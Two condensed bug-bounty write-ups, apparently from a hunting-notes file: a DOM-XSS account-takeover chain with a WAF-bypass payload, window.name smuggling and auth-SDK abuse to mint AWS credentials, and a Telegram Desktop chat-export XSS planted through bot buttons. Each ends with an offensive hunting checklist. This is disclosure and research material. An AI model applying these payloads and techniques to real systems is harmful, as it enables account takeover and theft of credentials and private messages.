Four-defect one-click ATO chain (HackerOne, large platform, Akamai-fronted wildcard scope). DEFECT 1 - THE SINK: a shared React error-page component (rendered for named error conditions: clock drift, filter failures, auth timeouts) shows an action button whose onClick reads the backURL query parameter and calls window.location.assign(r) with NO scheme/host validation - window.location.assign executes a javascript: URL synchronously in the calling document's origin. The only gate: the button's action label must be 'Reload Page' or 'Please try again.' (determined by the error type named in the URL path) for the dangerous branch - so the entry point is an error path rendering 'Reload Page' that looks like a routine timing error, with nothing suspicious in the URL bar. DEFECT 2 - THE WALL AND ITS MODEL: Akamai 403'd every classic vector (~80 probes): javascript:alert(1), percent/double-encoded parens, eval(name), Function(name)(), setTimeout(name), [].constructor.constructor(name)(), unicode escapes, zero-width space, overlong UTF-8. THE METHOD THAT WORKED: stop probing variants and MODEL THE RULE - write down what every BLOCKED payload has in common (a JavaScript keyword sitting directly adjacent to an opening paren: alert(, eval(, Function(, setTimeout() versus what every PASSING payload has in common (some non-whitespace token between keyword and paren). The rule was a regex matching keyword-immediately-followed-by-paren. WINNING PAYLOAD: javascript:top["setTimeout"](name) - bracket-notation property access contains no keyword adjacent to a paren, so Akamai passes it (HTTP 200); the browser resolves top["setTimeout"] to window.setTimeout, which with a string argument evaluates it as JavaScript (same as eval, without the word eval appearing in the URL). DEFECT 3 - THE SMUGGLING CHANNEL: window.name is a per-tab string property that SURVIVES CROSS-ORIGIN NAVIGATION - it belongs to the tab, not the document, and is not governed by the same-origin policy (a design predating postMessage). The attacker page is four lines: set window.name to the full payload (1896 chars), then location.href = the vulnerable error URL with backURL=javascript:top["setTimeout"](name). The victim sees a real application URL with a 'Time Sync Error' page and clicks Reload Page - the payload is NEVER in the URL, never in any request, never inspected by the WAF; the URL contains only the harmless dispatcher. window.name separates TRANSPORT from PAYLOAD: the WAF sees the dispatcher, the tab carries the code. DEFECT 4 - THE AMPLIFIER: every page on the platform loads two first-party SDK bundles from the platform CDN that install a global authentication object with 21 methods, including getAuthSession() (full session metadata + profile), getJWTToken() (signed platform JWT), getTempAWSCreds(domain) (live AWS STS temporary credentials for a chosen domain), getCatapultId() (Cognito identity pool ID). These methods make credentialed XHR calls to the platform's IAM endpoints - the browser attaches the session cookie automatically EVEN IF IT IS HTTPONLY - and return the IAM responses directly to the calling JavaScript. THE SDK IS THE COOKIE: you never need document.cookie; call getTempAWSCreds() and receive an access key ID, secret, and session token. The platform exposed TWO different AWS domains to standard users - two separate AWS accounts reachable from a single javascript: URL. IMPACT (tested on own account): 9 webhook POSTs in 8 seconds - full session profile, a 1488-char RS256 JWT accepted as bearer at every platform API for ~15 minutes (decoded payload: legal name, email, home address, graduation date, cohort year - regulated education records, possibly a minor), and live STS credentials resolving to a named IAM user role in each of two AWS accounts. THE FOUR INDEPENDENT FIXES: (1) parse backURL with new URL() and reject any protocol != https (kills the chain regardless of the WAF); (2) a WAF rule rejecting any javascript: scheme outright regardless of surrounding syntax (regex keyword-paren rules have a structural hole - bracket notation breaks adjacency); (3) nothing browser-level can fix window.name - the only mitigation is fixing the sink (nothing left for the channel to deliver to); (4) global auth SDKs change XSS severity: if a page exposes methods that mint JWTs, temp AWS creds, signed requests, or profile objects, the question is no longer 'can I steal the cookie' but 'what does the platform already expose to JavaScript after login'. Battery: (1) hunt javascript: URL sinks in error/redirect components: grep bundles for location.assign / location.replace / location.href consumers of query params (backURL, redirect, next, continue, returnUrl) and check scheme validation - the button-label gate pattern (action text controlling which branch runs) is common in shared error components; (2) when WAF-blocked, MODEL the rule instead of probing more encodings: tabulate blocked-vs-passing payloads and find the structural discriminator (keyword-paren adjacency here); then test bracket-notation dispatchers (top["setTimeout"], Reflect.apply(top[name], null, [...]), Promise.resolve(name).then(top[name])) that break keyword-adjacency; (3) remember setTimeout/setInterval with a STRING argument is an eval-equivalent sink that avoids the eval keyword in the URL; (4) use window.name as the payload carrier for any javascript:-URL or DOM-XSS sink behind a WAF - the payload never crosses the network; the attacker page sets window.name then redirects (works for any sink that evaluates a global or window-attached value); (5) after achieving execution, enumerate the page's global SDK surface BEFORE reaching for document.cookie: platform.core.iam-style objects, getJWTToken / getTempAWSCreds / getAuthSession methods, Cognito identity pool IDs - the SDK often mints credentials the cookie flags are meant to protect; (6) test each AWS domain/region the SDK can mint creds for - one XSS can yield credentials in MULTIPLE accounts; (7) frame the report on what the SDK exposes (signed JWT bearer + STS creds), not on cookie theft - HttpOnly is irrelevant when the SDK authenticates on your behalf.

> Source: https://alvinferd.medium.com/chaining-a-dom-xss-sink-waf-bypass-cross-origin-smuggling-and-sdk-abuse-into-one-click-account-6c1a7095f8e1

---

## Chat-export HTML as an unsanitized secondary rendering surface - the export code HTML-encodes message text and sender names through SerializeString() but writes BUTTON TEXT raw (button.text.toUtf8()), so a bot that has NO API access to the group (privacy mode) plants a script in an inline button that survives forwarding, lies dormant for months, and executes with full chat-content access the moment anyone exports the chat to HTML and opens the file

Real Telegram Desktop vulnerability (ExPatch research; fixed silently in Beta v6.9.4 / stable v7.0.1, July 2026, no advisory, no CVE; the researchers declined the $500 bounty and published post-fix when Telegram refused disclosure even for already-addressed issues). THE BUG, at source level: Telegram Desktop's export-to-HTML lives in export_output_html.cpp. Message text, sender names and other fields are cleaned by a helper, SerializeString() - it turns <, >, &, ", ' into HTML entities, converts line breaks to <br>, and hex-encodes ASCII control characters. BUTTON TEXT DID NOT GET THAT TREATMENT: one line simply wrote button.text.toUtf8() into the page, so any HTML inside a bot's inline-button text became live markup in the exported file - script tags included. The line shipped in stable v4.15.1 (March 2024) and stayed in production about two years and four months. The fix was one call: SerializeString(button.text.toUtf8()) - and the same commit closed a bonus JS-injection vector where copy-callback button content was interpolated UNESCAPED into an onclick="return ShowTextCopied('...')" attribute (backslashes and single quotes into a JS string literal). WHY NOBODY NOTICED FOR TWO YEARS: Telegram's own apps never run a browser - button text renders as plain characters there, and with invisible-filler padding the button looks empty anyway. 'The export code is where text becomes HTML, and it trusted that text. The app looked fine. The file didn't.' THE DELIVERY (no access needed): anyone can create a bot in minutes; the Bot API lets a bot attach inline buttons whose TEXT accepts any Unicode - HTML tags included; a keyboard consisting only of URL buttons SURVIVES FORWARDING (the CopyMarkupToForward rule), so any colleague forwarding one message carries the poisoned button into a group the bot has never touched and has zero API access to. The payload: thirty invisible U+3164 characters followed by a script tag, with the button URL pointing at a real-looking blog - the button looks empty but works as a link, nothing seems wrong. THE PRIVACY-MODE BOUNDARY BREAK (the sharpest lesson): Telegram bots in privacy mode are labeled 'has no access to messages' - the Bot API never delivers ordinary group conversation to them, which is exactly why adding utility bots (weather, polls, reminders) feels safe. HTML export breaks that boundary: the export writes the bot's own messages INCLUDING its buttons into the file, the script executes in the victim's browser when the file opens, and from there it reads every message in the document. 'The API never gave the bot that data. The export file did.' CVSS Scope Changed: the flaw is in the local export code, the damage happens in the browser, a different security context (CVSS 3.1 8.2, deliberately AV:L as the defensible score). DORMANCY AND SCALE: the payload sits in message history as dormant text doing nothing until someone exports the chat; one forward into a 200,000-member supergroup affects every future export that includes the message; members who join later inherit it too; it cannot be scanned (it is text inside Telegram's own database - 'you can block the script's URL; you can't scan the message itself'; it only turns into code when an unrelated legitimate action - exporting - happens, with a gap of months or years). IMPACT: on file open the script reads the DOM (.message.default - every message with sender and time), the chat header (name, type, member count), document.body.innerText (PoC capped at 200 KB by researcher choice, not a limit), and location.href (leaks the OS username and folder structure); it can rewrite the page entirely (the PoC replaced it with a fake Telegram verification form - a phishing primitive) AND EDIT HISTORY-AS-EVIDENCE: change timestamps, sender names and message text, hide, reorder or insert messages - if an exported chat is used in a compliance review or legal case, what is on screen is no longer trustworthy (server-side history and the disk file stay untouched, but nobody verifies against them). REMEDIATION GAP TO FLAG IN ANY SIMILAR REPORT: the update does NOT rewrite old files - exports made before the fix remain dangerous forever (advise re-exporting after updating, or opening old exports with JavaScript disabled; treat pre-fix exports as untrusted active content). POSITIONING vs the secondary-context anchor in this file (the CMS 45-XSS canary sweep: same stored input rendered unescaped in a different in-app context): THIS entry is the out-of-app instance - the secondary renderer is an ARTIFACT-GENERATING PIPELINE (export/backup/download-to-HTML), written by different code, opened in a different security context (the browser, often file://), and its sanitization coverage is per-FIELD, so one missed field in one writer function re-opens the whole channel. Battery: (1) enumerate every EXPORT/BACKUP/DOWNLOAD feature that writes user-controlled content into a browser-opened format (HTML/MHTML/SVG/XML export, chat export, report export, data takeout) and READ the writer code where available - list every field it serializes and check WHICH fields go through the escaping helper and which bypass it (the gap is per-field: button text missed while message text and sender names were covered); (2) plant benign canaries through EVERY content channel that survives into the artifact, especially channels with restricted live-access semantics (bot-delivered content, forwarded messages, system/copy-callback text) - the sender's live privileges are irrelevant to what the artifact renderer trusts; (3) export and view-source the artifact in a browser - do not rely on the live client's rendering (the live app 'looked fine' for two years because it never renders the payload as HTML); (4) treat API access boundaries as NOT applying to artifacts: privacy-mode bot restrictions, per-role content visibility, and API-level redaction all vanish when the export file flat-writes the raw stored bytes - test whether an entity with no API read access to a space can still get script into that space's export; (5) check forwarding/copy propagation rules (CopyMarkupToForward-class behaviors) as the delivery leg - the attacker needs one forward, not membership; (6) frame impact with the evidence-integrity angle where relevant (compliance/legal exports whose displayed content can be silently rewritten) and the dormancy angle (planted today, fires on every future export; unscannable as text); (7) in the report, state explicitly that old artifacts stay poisoned post-fix - remediation must include regenerating exports, not just patching the writer; (8) also probe the artifact's INLINE EVENT HANDLERS (onclick= and friends) for string-interpolation injection into JS string contexts - a separate bug class from HTML escaping, closed by the same commit here.

> Source: https://medium.com/@expatch/telegram-asked-us-to-stay-silent-about-an-xss-we-published-it-anyway-7bee8d2027a1
